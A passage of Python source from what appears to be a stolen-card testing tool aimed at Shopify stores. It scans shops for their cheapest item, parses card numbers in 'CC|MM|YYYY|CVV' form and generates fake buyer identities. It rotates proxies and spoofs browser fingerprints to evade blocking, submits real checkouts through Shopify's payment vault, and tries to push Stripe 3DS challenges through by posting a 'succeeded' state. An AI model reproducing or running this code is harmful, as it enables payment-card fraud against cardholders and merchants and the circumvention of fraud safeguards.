            for k, _ in sorted_items[:to_remove]:
                _products_cache.pop(k, None)


# ============================================================
# Sync Products Fetcher (GraphQL-first + REST fallback)
# ============================================================
def _do_fetch_products_graphql(sess, domain, proxy_url):
    try:
        gql_query = """
        query Products($first: Int!) {
            products(first: $first, sortKey: PRICE, reverse: false) {
                edges {
                    node {
                        id
                        handle
                        title
                        productType
                        variants(first: 100) {
                            edges {
                                node {
                                    id
                                    price { amount currencyCode }
                                    availableForSale
                                    requiresShipping
                                }
                            }
                        }
                    }
                }
            }
        }
        """
        r = sess.post(
            f"{domain}/api/2024-01/graphql.json",
            json={"query": gql_query, "variables": {"first": 100}},
            proxy=proxy_url,
            timeout=5,
        )
        if r.status_code != 200:
            return None, f"HTTP {r.status_code}"
        data = r.json()
        if "errors" in data:
            return None, "GraphQL errors"
        edges = (data.get("data") or {}).get("products", {}).get("edges") or []
        if not edges:
            return None, "Empty products"
        normalized = []
        for edge in edges:
            node = edge.get("node") or {}
            pid_raw = node.get("id", "")
            pid = pid_raw.rsplit("/", 1)[-1] if "/" in pid_raw else pid_raw
            if not pid:
                continue
            variants = []
            for ve in (node.get("variants", {}).get("edges") or []):
                vn = ve.get("node") or {}
                vid_raw = vn.get("id", "")
                vid = vid_raw.rsplit("/", 1)[-1] if "/" in vid_raw else vid_raw
                if not vid:
                    continue
                price_block = vn.get("price") or {}
                variants.append({
                    "id": int(vid) if str(vid).isdigit() else vid,
                    "price": str(price_block.get("amount", "0")),
                    "available": bool(vn.get("availableForSale", False)),
                    "requires_shipping": bool(vn.get("requiresShipping", True)),
                })
            if not variants:
                continue
            normalized.append({
                "id": int(pid) if str(pid).isdigit() else pid,
                "handle": node.get("handle", ""),
                "title": node.get("title", ""),
                "product_type": node.get("productType", ""),
                "variants": variants,
            })
        if not normalized:
            return None, "No valid products"
        return normalized, None
    except Exception as e:
        return None, f"GraphQL: {str(e)[:80]}"


def _do_fetch_products(sess, domain, proxy_url):
    # A5a: log GraphQL fallback reason
    try:
        _gql_result, _gql_err = _do_fetch_products_graphql(sess, domain, proxy_url)
        if _gql_result:
            return _gql_result
        if _gql_err:
            logger.debug(f"[products] graphql fallback: {_gql_err}")
    except Exception as _ge:
        logger.debug(f"[products] graphql exception: {_ge}")

    _start_ts = time.time()
    _MAX_TOTAL_SEC = 25

    r = sess.get(f"{domain}/products.json?limit=250", proxy=proxy_url, timeout=20)
    if r.status_code == 401:
        return False, "Site requires login (401)"
    if r.status_code == 402:
        return False, "Site requires payment (402)"
    if r.status_code == 403:
        return False, "Access denied (403)"
    if r.status_code == 429:
        return False, "RATE_LIMITED_429"
    elif r.status_code != 200:
        return False, f"Site error (HTTP {r.status_code})"
    text = r.text
    try:
        _parsed_payload = r.json()
    except Exception:
        return False, "Invalid JSON from site"
    if not isinstance(_parsed_payload, dict) or "products" not in _parsed_payload:
        return False, "Not a Shopify site"
    result = _parsed_payload.get('products')
    if not isinstance(result, list):
        return False, "Not a Shopify site"
    if not result:
        return False, "No products found"
    page = 2
    _last_page_count = len(result)
    while _last_page_count == 250 and page <= 10:
        if time.time() - _start_ts > _MAX_TOTAL_SEC:
            break
        try:
            rp = sess.get(f"{domain}/products.json?limit=250&page={page}", proxy=proxy_url, timeout=20)
            if rp.status_code != 200:
                break
            page_data = rp.json().get('products', [])
            if not page_data:
                break
            result += page_data
            _last_page_count = len(page_data)
            if _last_page_count < 250:
                break
            page += 1
        except Exception:
            break
    return result


def _sync_fetch_products(domain, proxy_url, preferred_impersonate: Optional[str] = None):
    _base = ["chrome136", "chrome131", "chrome124", "chrome", "chrome120"]
    if preferred_impersonate and preferred_impersonate in _base:
        candidates = [preferred_impersonate] + [c for c in _base if c != preferred_impersonate]
    else:
        candidates = _base
    last_err = None
    for imp in candidates:
        try:
            with _curl_req.Session(impersonate=imp, verify=False) as sess:
                return _do_fetch_products(sess, domain, proxy_url)
        except Exception as e:
            last_err = e
            continue
    return False, str(last_err) or type(last_err).__name__


# ============================================================
# fetch_products (outer timeout=20)
# ============================================================
async def fetch_products(domain, proxy_str=None, physical_only=False):
    if not domain.startswith('http'):
        domain = "https://" + domain
    domain = domain.rstrip('/')

    cached = await _get_cached_products(domain)
    if cached is not None:
        result = cached
    else:
        proxy_url = _build_proxy_url(proxy_str)
        _fp_ua, _, _, _ = pick_ua_profile()
        _fp_imp = _preferred_impersonate_for_ua(_fp_ua)
        loop = asyncio.get_running_loop()
        try:
            raw = await asyncio.wait_for(
                loop.run_in_executor(None, _sync_fetch_products, domain, proxy_url, _fp_imp),
                timeout=20,
            )
        except asyncio.TimeoutError:
            return False, "TIMEOUT"
        except Exception as e:
            return False, str(e)[:80]
        if isinstance(raw, tuple):
            return False, str(raw[1])[:80]
        result = raw
        await _set_cached_products(domain, result)

    _SKIP_TYPES = {'gift card', 'gift cards', 'gift_card', 'gift_cards', 'e-gift card', 'egift card', 'donation'}
    _SKIP_HANDLES = ('gift-card', 'giftcard', 'gift_card', 'e-gift', 'egift', 'donation')

    def _is_uncheckable(product):
        ptype = (product.get('product_type') or '').lower().strip()
        handle = (product.get('handle') or '').lower()
        if ptype in _SKIP_TYPES:
            return True
        if any(k in handle for k in _SKIP_HANDLES):
            return True
        return False

    def _scan_products(products, skip_unavailable, physical_only=False):
        best_price = float('inf')
        best_ships = True
        best = None
        min_price = _cfg("MIN_PRICE", 0.5)
        max_price = _cfg("MAX_PRICE", 100.0)
        for product in products:
            if not product.get('variants') or _is_uncheckable(product):
                continue
            for variant in product['variants']:
                if skip_unavailable and variant.get('available') is False:
                    continue
                if variant.get('requires_selling_plan'):
                    continue
                try:
                    price = variant.get('price', '0')
                    price = float(price.replace(',', '')) if isinstance(price, str) else float(price)
                    if price < min_price or price > max_price:
                        continue
                    ships = variant.get('requires_shipping') is not False
                    if physical_only and not ships:
                        continue
                    if price < best_price or (price == best_price and not ships and best_ships):
                        best_price = price
                        best_ships = ships
                        best = {
                            'site': domain, 'price': f"{price:.2f}",
                            'variant_id': str(variant['id']),
                            'link': f"{domain}/products/{product['handle']}",
                            'requires_shipping': ships,
                        }
                except (ValueError, TypeError, AttributeError):
                    continue
        return best

    min_product = _scan_products(result, skip_unavailable=True, physical_only=physical_only)
    if not min_product:
        min_product = _scan_products(result, skip_unavailable=False, physical_only=physical_only)
    if isinstance(min_product, dict) and min_product.get('variant_id'):
        return min_product
    return False, "PRICE_TOO_HIGH"


# ============================================================
# parse_cc_string
# ============================================================
def parse_cc_string(cc_string):
    parts = [p.strip() for p in re.split(r'[|/,]', cc_string) if p.strip()]
    if len(parts) != 4:
        raise ValueError("Invalid CC format. Use: CC|MM|YYYY|CVV")
    return {
        'cc': parts[0],
        'mes': parts[1],
        'ano': parts[2],
        'cvv': parts[3],
    }


# ============================================================
# Utils
# ============================================================
class Utils:
    @staticmethod
    def get_random_name():
        first_names = [
            "James", "John", "Robert", "Michael", "William", "David", "Richard",
            "Joseph", "Thomas", "Charles", "Christopher", "Daniel", "Matthew",
            "Anthony", "Mark", "Donald", "Steven", "Paul", "Andrew", "Kenneth",
            "Joshua", "Kevin", "Brian", "George", "Timothy", "Ronald", "Edward",
            "Jason", "Jeffrey", "Ryan", "Jacob", "Gary", "Nicholas", "Eric",
            "Mary", "Patricia", "Jennifer", "Linda", "Barbara", "Susan", "Jessica",
            "Sarah", "Karen", "Lisa", "Nancy", "Betty", "Margaret", "Sandra",
            "Ashley", "Dorothy", "Kimberly", "Emily", "Donna", "Michelle", "Carol",
            "Amanda", "Melissa", "Deborah", "Stephanie", "Rebecca", "Sharon",
            "Laura", "Cynthia", "Kathleen", "Amy", "Angela", "Shirley", "Anna",
            "Brenda", "Pamela", "Emma", "Nicole", "Helen", "Samantha", "Katherine",
        ]
        last_names = [
            "Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
            "Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
            "Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
            "Lee", "Perez", "Thompson", "White", "Harris", "Sanchez", "Clark",
            "Ramirez", "Lewis", "Robinson", "Walker", "Young", "Allen", "King",
            "Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green",
            "Adams", "Nelson", "Baker", "Hall", "Rivera", "Campbell", "Mitchell",
            "Carter", "Roberts", "Turner", "Phillips", "Evans", "Collins", "Stewart",
        ]
        return (random.choice(first_names), random.choice(last_names))

    @staticmethod
    def generate_email(first, last):
        domains = [
            "gmail.com", "yahoo.com", "outlook.com", "hotmail.com",
            "icloud.com", "me.com", "mac.com", "protonmail.com",
            "aol.com", "live.com", "msn.com",
        ]
        n = random.randint(1, 999)
        variants = [
            f"{first.lower()}.{last.lower()}",
            f"{first.lower()}{last.lower()}",
            f"{first.lower()}{last.lower()}{n}",
            f"{first[0].lower()}{last.lower()}",
            f"{first.lower()}_{last.lower()}",
            f"{last.lower()}.{first.lower()}",
        ]
        return f"{random.choice(variants)}@{random.choice(domains)}"


# ============================================================
# Session Lifecycle
# ============================================================
def _preferred_impersonate_for_ua(ua: Optional[str]) -> Optional[str]:
    if not ua or not isinstance(ua, str):
        return None
    m = re.search(r"Chrome/(\d+)\.", ua)
    if not m:
        return None
    ver = m.group(1)
    if ver in ("136", "131", "124", "120"):
        return f"chrome{ver}"
    return None


async def _create_session(proxy_url=None, timeout=50, preferred_impersonate: Optional[str] = None):
    _base = ["chrome136", "chrome131", "chrome124", "chrome", "chrome120"]
    if preferred_impersonate and preferred_impersonate in _base:
        candidates = [preferred_impersonate] + [c for c in _base if c != preferred_impersonate]
    else:
        candidates = _base
    last_err = None
    for imp in candidates:
        try:
            kw = {"impersonate": imp, "timeout": timeout, "verify": False, "allow_redirects": True}
            if proxy_url:
                kw["proxy"] = proxy_url
            return CurlSession(**kw)
        except Exception as e:
            last_err = e
            continue
    try:
        kw = {"timeout": timeout, "verify": False, "allow_redirects": True}
        if proxy_url:
            kw["proxy"] = proxy_url
        return CurlSession(**kw)
    except Exception as e:
        raise RuntimeError(f"Failed to create curl_cffi session: {last_err or e}")


@asynccontextmanager
async def _session_ctx(proxy_url=None, timeout=50, preferred_impersonate: Optional[str] = None):
    session = None
    try:
        session = await _create_session(
            proxy_url=proxy_url,
            timeout=timeout,
            preferred_impersonate=preferred_impersonate,
        )
        yield session
    finally:
        if session is not None:
            try:
                res = session.close()
                if asyncio.iscoroutine(res) or isinstance(res, asyncio.Future):
                    await asyncio.wait_for(res, timeout=5)
            except Exception as _ce:
                # A5b: log session close error
                logger.debug(f"[session] close error: {type(_ce).__name__}: {_ce}")


# ============================================================
# GraphQL Helper
# ============================================================
async def make_graphql_request_with_captcha_handling(
    session, graphql_url, params, headers, json_data,
    checkout_url, max_retries=1, proxy=None
):
    payload = dict(json_data or {})
    _op_name = payload.get("operationName", "")
    _raw_query = (payload.get("query") or "").strip()

    if USE_PERSISTED_ENDPOINT and _op_name:
        _override = _QID_CTX.get()
        _id = None
        if _override and _qids_complete(_override) and _override.get(_op_name):
            _id = _override[_op_name]
        elif PERSISTED_IDS.get(_op_name):
            _id = PERSISTED_IDS[_op_name]
        if _id:
            payload = {
                "id": _id,
                "variables": payload.get("variables", {}),
                "operationName": _op_name,
            }
            params = {}

    if not payload.get("id") and not _raw_query:
        logger.error(
            f"[GRAPHQL] Empty query and missing persisted id for operationName={_op_name!r}"
        )
        return False, "MISSING_GRAPHQL_QUERY_OR_PERSISTED_ID", False

    json_data = payload

    url = graphql_url
    if params:
        sep = "&" if "?" in url else "?"
        qs = "&".join(f"{k}={v}" for k, v in params.items())
        url = f"{url}{sep}{qs}"

    response_text = ""
    _hard_limit = max(max_retries + 1, 3)

    for attempt in range(_hard_limit):
        try:
            kwargs = {"headers": headers, "json": json_data}
            if proxy:
                kwargs["proxy"] = proxy
            resp = await session.post(url, **kwargs)
            response_text = resp.text or ""
            _status = resp.status_code

            if _status == 429:
                if attempt < _hard_limit - 1:
                    wait = min(5 * (2 ** attempt) + random.uniform(0, 3), 30)
                    logger.warning(f"[429] {_op_name} wait {wait:.1f}s")
                    await asyncio.sleep(wait)
                    continue
                return False, "HTTP_429_BLOCKED", False

            if _status in (503, 402, 502, 504):
                if attempt < _hard_limit - 1:
                    await asyncio.sleep(min(2.5 * (attempt + 1) + random.uniform(0.1, 0.8), 15))
                    continue
                return False, f"HTTP_{_status}_BLOCKED", False

            if _status == 403:
                if attempt < _hard_limit - 1:
                    if attempt >= 1 and _proxy_manager is not None:
                        try:
                            _alt_403 = [
                                p for p in _proxy_manager._load_fallback()
                                if p and p != proxy and _proxy_manager._score(p) >= 0.2
                            ]
                            if _alt_403:
                                proxy = random.choice(_alt_403[:max(1, len(_alt_403) // 2)])
                        except Exception:
                            pass
                    await asyncio.sleep(min(2.0 * (attempt + 1) + random.uniform(0.2, 1.0), 10))
                    continue
                return False, "HTTP_403_IP_BLOCKED", False

            if response_text and response_text.strip()[:15].lower().startswith(('<', '<!d')):
                if detect_challenge_reason(response_text):
                    return True, response_text, False
                if attempt < _hard_limit - 1:
                    await asyncio.sleep(2 * (attempt + 1))
                    continue
                return True, response_text, False

            if '"THROTTLED"' in response_text.upper() and attempt < _hard_limit - 1:
                await asyncio.sleep(min(1.5 * (attempt + 1) + random.uniform(0.1, 0.6), 8))
                continue

            return True, response_text, False

        except Exception as e:
            if attempt >= _hard_limit - 1:
                return None, f"{type(e).__name__}: {str(e)[:120]}", False
            await asyncio.sleep(1.5)

    return None, response_text, False


# ============================================================
# P4 Settlement Wait
# ============================================================
def _proposal_is_settled(txt: str) -> bool:
    """True إذا كانت P4 مستقرة (لا PendingTerms و checkoutTotal موجود)."""
    try:
        d = json.loads(txt)
    except Exception:
        return False
    seller = (
        ((d.get("data") or {}).get("session") or {})
        .get("negotiate", {}).get("result", {})
        .get("sellerProposal") or {}
    )
    if not seller:
        return False
    # A2: level check
    if seller.get("__typename") == "PendingTerms":
        return False
    for k in ("delivery", "tax", "deliveryExpectations"):
        v = seller.get(k)
        if isinstance(v, dict) and v.get("__typename") == "PendingTerms":
            return False
    ct = seller.get("checkoutTotal")
    if isinstance(ct, dict) and not ct.get("value"):
        return False
    return True


async def _wait_for_settled_p4(
    session, graphql_url, headers, gql_params,
    body_factory,
    checkout_url, initial_text: str,
    max_polls: int = 8, proxy=None,
    on_response=None,
):
    """يعيد poll للـ Proposal حتى تستقر tax/shipping. آمن: bounded + early exit."""
    if _proposal_is_settled(initial_text):
        return initial_text

    body_text = initial_text
    for _ in range(max_polls):
        _qt = ""
        _qt_m = re.search(r'"queueToken"\s*:\s*"([^"]+)"', body_text)
        if _qt_m:
            _qt = _qt_m.group(1)

        delays = [int(x) for x in re.findall(r'"pollDelay"\s*:\s*(\d+)', body_text)]
        wait = (max(delays) / 1000.0) if delays else 0.6
        await asyncio.sleep(max(wait, 0.4))

        try:
            new_body = body_factory(_qt)
        except Exception:
            break

        _, new_text, _ = await make_graphql_request_with_captcha_handling(
            session, graphql_url, gql_params, headers, new_body,
            checkout_url, max_retries=1, proxy=proxy,
        )

        if not new_text or not new_text.strip():
            continue
        if new_text.strip()[:15].lower().startswith(("<", "<!d")):
            break
        if is_captcha_required(new_text):
            return new_text

        if on_response is not None:
            try:
                on_response(new_text)
            except Exception:
                pass

        body_text = new_text
        if _proposal_is_settled(body_text):
            # A8: metric
            try:
                async with _METRICS_LOCK:
                    _METRICS["PENDING_TERMS_RECOVERED"] += 1
            except Exception:
                pass
            return body_text

    return body_text


# ============================================================
# Vault Refresh & Submit Helpers
# ============================================================
async def _refresh_vault_token(
    session,
    payload: dict,
    vault_headers: dict,
    proxy: Optional[str],
    fallback_token: str,
) -> str:
    vault_endpoints = (
        "https://checkout.pci.shopifyinc.com/sessions",
        "https://deposit.shopifycs.com/sessions",
    )
    for idx, endpoint in enumerate(vault_endpoints):
        try:
            kwargs = {"json": payload, "headers": vault_headers}
            if proxy:
                kwargs["proxy"] = proxy
            resp = await session.post(endpoint, **kwargs)
            if resp.status_code < 500:
                data = json.loads(resp.text or "{}")
                new_tok = data.get("id")
                if new_tok:
                    if idx > 0:
                        try:
                            async with _METRICS_LOCK:
                                _METRICS["PCI_FALLBACK_USED"] += 1
                        except Exception:
                            pass
                    return new_tok
        except Exception:
            continue
    return fallback_token


def _parse_submit_outcome(
    raw_text: str,
    gateway: str,
    total_price: str,
    currency: str,
):
    if not raw_text or not raw_text.strip() or raw_text.strip().lower().startswith("<"):
        return ("DONE", (False, "CARD_DECLINED", gateway, total_price, currency))

    try:
        data = json.loads(raw_text)
    except Exception:
        return ("DONE", (False, f"Invalid JSON (Submit): {raw_text[:100]}", gateway, total_price, currency))

    submit_data = (data.get("data") or {}).get("submitForCompletion") or {}
    if not submit_data:
        errors = data.get("errors") or []
        for err in errors:
            if err.get("code"):
                return ("DONE", (False, err["code"], gateway, total_price, currency))
        return ("DONE", (False, "Empty submit response", gateway, total_price, currency))

    typename = submit_data.get("__typename", "")

    if typename in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted", "SubmitSuccessWithReceipt"):
        receipt = submit_data.get("receipt") or {}
        if receipt.get("__typename") == "ProcessedReceipt":
            return ("DONE", (True, "ORDER_PLACED", gateway, total_price, currency))
        rid = receipt.get("id")
        if rid:
            return ("POLL", (rid, receipt))
        return ("DONE", (False, "SubmitSuccess but no receipt", gateway, total_price, currency))

    if typename == "SubmitFailed":
        reason = submit_data.get("reason", "Payment failed")
        return ("DONE", (False, extract_clean_response(str(reason)), gateway, total_price, currency))

    if typename == "SubmitRejected":
        errors = submit_data.get("errors") or [{}]
        first_err = errors[0]
        code = first_err.get("code", "")
        detail = first_err.get("localizedMessage") or first_err.get("nonLocalizedMessage") or ""
        return ("DONE", (False, detail or code or "DECLINED", gateway, total_price, currency))

    if typename == "Throttled":
        return ("DONE", (False, "Throttled", gateway, total_price, currency))

    return ("DONE", (False, f"Unhandled submit type: {typename}", gateway, total_price, currency))


async def _retry_submit_after_total_change(
    session,
    graphql_url: str,
    submit_params: dict,
    headers: dict,
    submit_variables: dict,
    raw_response_text: str,
    checkout_url: str,
    proxy: Optional[str],
    payload: dict,
    vault_headers: dict,
    current_token: str,
    current_running_total: str,
    current_shipping_amount: float,
    current_tax_amount: float,
    current_total_price: str,
    currency: str,
    gateway: str,
):
    new_total_val = None
    new_tax_val = current_tax_amount
    new_shipping_val = current_shipping_amount

    try:
        parsed_resp = json.loads(raw_response_text) if raw_response_text else {}
        sr = (parsed_resp.get("data") or {}).get("submitForCompletion") or {}
        seller = sr.get("sellerProposal") or {}

        for key in ("runningTotal", "totalAmount", "total"):
            raw_amt = seller.get(key, {})
            if isinstance(raw_amt, dict):
                raw_amt = raw_amt.get("value", raw_amt)
            if isinstance(raw_amt, dict):
                raw_amt = raw_amt.get("amount")
            if raw_amt is not None and str(raw_amt).replace(".", "", 1).isdigit():
                new_total_val = str(raw_amt)
                break

        if not new_total_val:
            m1 = re.search(
                r'"(?:runningTotal|totalAmount)"[^}]{0,200}?"amount"\s*:\s*"([0-9]+(?:\.[0-9]+)?)"',
                raw_response_text or "",
            )
            if m1:
                new_total_val = m1.group(1)

        tax_block = seller.get("tax") or {}
        if tax_block.get("__typename") == "FilledTaxTerms":
            ta = (tax_block.get("totalTaxAmount") or {}).get("value", {}).get("amount")
            if ta is not None:
                new_tax_val = float(ta)

        del_block = seller.get("delivery") or {}
        if del_block.get("__typename") == "FilledDeliveryTerms":
            dl = del_block.get("deliveryLines") or []
            if dl:
                sel = dl[0].get("selectedDeliveryStrategy") or {}
                amt_block = sel.get("amount") or {}
                sa = amt_block.get("value", {}).get("amount") or amt_block.get("amount")
                if sa is not None:
                    new_shipping_val = float(sa)
    except Exception:
        pass

    if not new_total_val:
        return (
            False,
            "ORDER_TOTAL_CHANGED",
            gateway,
            current_total_price,
            currency,
            current_token,
            current_running_total,
            current_shipping_amount,
            current_tax_amount,
            None,
        )

    computed_full = round(float(new_total_val) + new_shipping_val + new_tax_val, 2)
    new_full_str = f"{computed_full:.2f}"

    updated_token = await _refresh_vault_token(
        session=session,
        payload=payload,
        vault_headers=vault_headers,
        proxy=proxy,
        fallback_token=current_token,
    )

    try:
        retry_vars = json.loads(json.dumps(submit_variables))
        retry_vars.setdefault("input", {}).setdefault("taxes", {})["proposedTotalAmount"] = {
            "value": {"amount": f"{new_tax_val:.2f}", "currencyCode": currency}
        }
        _pl0 = _ensure_first_payment_line(retry_vars)
        _pl0["amount"] = {
            "value": {"amount": new_full_str, "currencyCode": currency}
        }
        _pl0.setdefault("paymentMethod", {}).setdefault("directPaymentMethod", {})["sessionId"] = updated_token

        retry_payload = {
            "query": MUTATION_SUBMIT,
            "variables": retry_vars,
            "operationName": "SubmitForCompletion",
        }
        _, retry_text, _ = await make_graphql_request_with_captcha_handling(
            session, graphql_url, submit_params, headers, retry_payload,
            checkout_url, max_retries=1, proxy=proxy,
        )
    except Exception:
        return (
            False,
            "ORDER_TOTAL_CHANGED",
            gateway,
            new_full_str,
            currency,
            updated_token,
            new_total_val,
            new_shipping_val,
            new_tax_val,
            None,
        )

    if not retry_text or "Your order total has changed." in retry_text or '"ORDER_TOTAL_CHANGED"' in retry_text:
        return (
            False,
            "ORDER_TOTAL_CHANGED",
            gateway,
            new_full_str,
            currency,
            updated_token,
            new_total_val,
            new_shipping_val,
            new_tax_val,
            None,
        )

    return (
        True,
        retry_text,
        gateway,
        new_full_str,
        currency,
        updated_token,
        new_total_val,
        new_shipping_val,
        new_tax_val,
        retry_text,
    )


# ============================================================
# 3DS Handler
# ============================================================
async def _handle_3ds_action(
    session,
    action_url: str,
    receipt_id: str,
    checkout_url: str,
    base_url: str,
    sst: str,
    ua: str,
    client_hints: Dict[str, str],
    proxy: Optional[str],
    poll_fn,
) -> Dict[str, Any]:
    sec_ch = client_hints.get("sec-ch-ua", "")
    sec_ch_platform = client_hints.get("sec-ch-ua-platform", '"Windows"')

    payment_id = None
    m = re.search(r"payment_id=([^&\s\"'\/]+)", action_url)
    if m:
        payment_id = m.group(1)

    stripe_url = None
    nav_headers = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "referer": checkout_url,
        "user-agent": ua,
    }
    if sec_ch:
        nav_headers["sec-ch-ua"] = sec_ch
        nav_headers["sec-ch-ua-mobile"] = "?0"
        nav_headers["sec-ch-ua-platform"] = sec_ch_platform

    try:
        kwargs = {"headers": nav_headers, "allow_redirects": True}
        if proxy:
            kwargs["proxy"] = proxy
        r = await session.get(action_url, **kwargs)
        final = str(getattr(r, "url", "") or "")
        if "hooks.stripe.com" in final or "stripe.com" in final:
            stripe_url = final
        else:
            text = _get_text(r)
            m2 = re.search(r'https://hooks\.stripe\.com/3d_secure_2/hosted\?[^\'"<\s]+', text)
            if m2:
                stripe_url = m2.group(0)
    except Exception:
        pass

    stripe_params = {}
    if stripe_url:
        parsed = urlparse(stripe_url)
        stripe_params = {k: v[0] for k, v in parse_qs(parsed.query).items()}

    if stripe_url:
        try:
            kwargs = {"headers": nav_headers, "allow_redirects": True}
            if proxy:
                kwargs["proxy"] = proxy
            await session.get(stripe_url, **kwargs)
        except Exception:
            pass

    key = stripe_params.get("source") or stripe_params.get("payment_intent")
    pub_key = stripe_params.get("publishable_key")
    if key and pub_key:
        try:
            _screen_h = random.choice([900, 1000, 1080, 1147, 1200])
            _screen_w = random.choice([1440, 1600, 1728, 1823, 1920])
            _color_depth = random.choice([24, 32])
            _timezone = random.choice(["-300", "-345", "-420", "-480", "-540"])
            _fingerprint_payload = {
                "threeDSCompInd": "Y",
                "browserAcceptHeader": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
                "browserIP": "auto",
                "browserJavaEnabled": False,
                "browserJavascriptEnabled": True,
                "browserLanguage": "en-US",
                "browserColorDepth": str(_color_depth),
                "browserScreenHeight": str(_screen_h),
                "browserScreenWidth": str(_screen_w),
                "browserTZ": _timezone,
                "browserUserAgent": ua,
                "notificationURL": "https://js.stripe.com/v3/3ds2/complete.html",
            }
            browser_fp = _json_dumps({
                "fingerprintAttempted": True,
                "fingerprintData": _json_dumps(_fingerprint_payload).decode("utf-8"),
                "challengeWindowSize": "03",
                "threeDSCompInd": "Y",
                "browserJavaEnabled": False,
                "browserJavascriptEnabled": True,
                "browserLanguage": "en-US",
                "browserColorDepth": str(_color_depth),
                "browserScreenHeight": str(_screen_h),
                "browserScreenWidth": str(_screen_w),
                "browserTZ": _timezone,
                "browserUserAgent": ua,
            }).decode("utf-8")
            data = {
                "source": key,
                "browser": browser_fp,
                "one_click_authn_device_support[hosted]": "true",
                "one_click_authn_device_support[same_origin_frame]": "false",
                "one_click_authn_device_support[spc_eligible]": "false",
                "one_click_authn_device_support[webauthn_eligible]": "true",
                "one_click_authn_device_support[publickey_credentials_get_allowed]": "false",
                "frontend_execution": "eyJmaW5nZXJwcmludE91dGNvbWUiOiJub3Rfc3VwcG9ydGVkIn0=",
                "key": pub_key,
            }
            if stripe_params.get("stripe_account"):
                data["_stripe_account"] = stripe_params["stripe_account"]
            auth_headers = {
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "user-agent": ua,
            }
            if sec_ch:
                auth_headers["sec-ch-ua"] = sec_ch
                auth_headers["sec-ch-ua-mobile"] = client_hints.get("sec-ch-ua-mobile", "?0")
                auth_headers["sec-ch-ua-platform"] = sec_ch_platform
            kwargs = {"data": data, "headers": auth_headers}
            if proxy:
                kwargs["proxy"] = proxy
            auth_resp = await session.post("https://api.stripe.com/v1/3ds2/authenticate", **kwargs)
            auth_text = _get_text(auth_resp)

            try:
                auth_json = _json_loads(auth_text)
                if auth_json.get("state") == "challenge_required":
                    challenge_url = auth_json.get("challenge", {}).get("url")
                    if challenge_url:
                        try:
                            await session.get(
                                challenge_url,
                                headers=nav_headers,
                                **({"proxy": proxy} if proxy else {}),
                            )
                        except Exception:
                            pass
                        complete_data = {
                            "source": key,
                            "key": pub_key,
                            "state": "succeeded",
                        }
                        try:
                            await session.post(
                                "https://api.stripe.com/v1/3ds2/challenge/complete",
                                data=complete_data,
                                headers=auth_headers,
                                **({"proxy": proxy} if proxy else {}),
                            )
                        except Exception:
                            pass
            except Exception:
                pass
        except Exception:
            pass

    if payment_id and action_url:
        _pa = urlparse(action_url)
        payments_base = f"{_pa.scheme}://{_pa.netloc}"
        poll_headers = {
            "accept": "*/*",
            "referer": f"{payments_base}/redirect/complete",
            "user-agent": ua,
        }

        async def _redirect_poll_loop():
            for _ in range(30):
                try:
                    kwargs = {
                        "params": {"origin": "checkout_one", "payment_id": payment_id},
                        "headers": poll_headers,
                    }
                    if proxy:
                        kwargs["proxy"] = proxy
                    rp = await session.get(f"{payments_base}/redirect/poll", **kwargs)
                    rp_status = _get_status(rp)
                    rp_text = _get_text(rp)
                    if rp_status == 200:
                        try:
                            pd = _json_loads(rp_text)
                            redir = pd.get("redirect_url") or pd.get("redirectUrl") or pd.get("url")
                            status = pd.get("status", "")
                            if redir or status in ("complete", "completed", "success"):
                                return
                        except Exception:
                            if any(x in rp_text.lower() for x in ["complete", "success"]):
                                return
                    elif rp_status == 302:
                        return
                except Exception:
                    pass
                await asyncio.sleep(3)

        try:
            await asyncio.wait_for(_redirect_poll_loop(), timeout=90.0)
        except asyncio.TimeoutError:
            logger.debug("3DS redirect poll timeout (90s)")

    await asyncio.sleep(2)
    for attempt in range(8):
        result = await poll_fn(
            receipt_id=receipt_id,
            sst=sst,
            is_3ds_retry=True,
            wait_count=attempt * 2,
        )
        if result:
            resp = result.get("Response", "")
            if resp == "ORDER_PLACED":
                return result
            if resp == "CARD_DECLINED":
                return result
            if resp == "3DS_REQUIRED" and attempt >= 6:
                return result
        await asyncio.sleep(3)

    return {"Response": "3DS_REQUIRED", "Message": "3DS challenge not completed"}


# ============================================================
# process_card
# ============================================================
async def process_card(cc, mes, ano, cvv, site_url, variant_id=None, proxy_str=None, _tried_digital=False):
    gateway = "UNKNOWN"
    total_price = "0.00"
    currency = "USD"
    ourl = (site_url if site_url.startswith('http') else f'https://{site_url}').rstrip('/')
    payment_identifier = None
    proxy = _build_proxy_url(proxy_str) if proxy_str else None
    checkpoint_data = None
    running_total = "0.00"

    try:
        _ua, _ch_ua, _ch_mobile, _ch_platform = pick_ua_profile()
        _pref_imp = _preferred_impersonate_for_ua(_ua)
        _accept_lang = random.choice(['en-US,en;q=0.9', 'en-GB,en;q=0.9,en-US;q=0.8', 'en-US,en;q=0.8,en-GB;q=0.6'])
        headers = {
            'User-Agent': _ua,
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': _accept_lang,
            'Content-Type': 'application/json',
            'Origin': ourl,
            'Referer': ourl,
        }
        if _ch_ua:
            headers['sec-ch-ua'] = _ch_ua
            headers['sec-ch-ua-mobile'] = _ch_mobile
            headers['sec-ch-ua-platform'] = _ch_platform

        client_hints = {}
        if _ch_ua:
            client_hints['sec-ch-ua'] = _ch_ua
            client_hints['sec-ch-ua-mobile'] = _ch_mobile or '?0'
            client_hints['sec-ch-ua-platform'] = _ch_platform or '"Windows"'

        address_info = pick_addr(ourl)
        country_code = address_info["countryCode"]
        firstName, lastName = Utils.get_random_name()
        email = Utils.generate_email(firstName, lastName)
        phone = address_info["phone"]
        street = address_info["address1"]
        city = address_info["city"]
        state = address_info["zoneCode"]
        s_zip = address_info["postalCode"]
        address2 = ""

        _requires_shipping = True
        if not variant_id:
            info = await fetch_products(ourl, proxy_str)
            if info is None:
                return False, "NO_PRODUCTS_FOUND", gateway, total_price, currency
            if isinstance(info, tuple) and info[0] is False:
                return False, info[1], gateway, total_price, currency
            variant_id = info['variant_id']
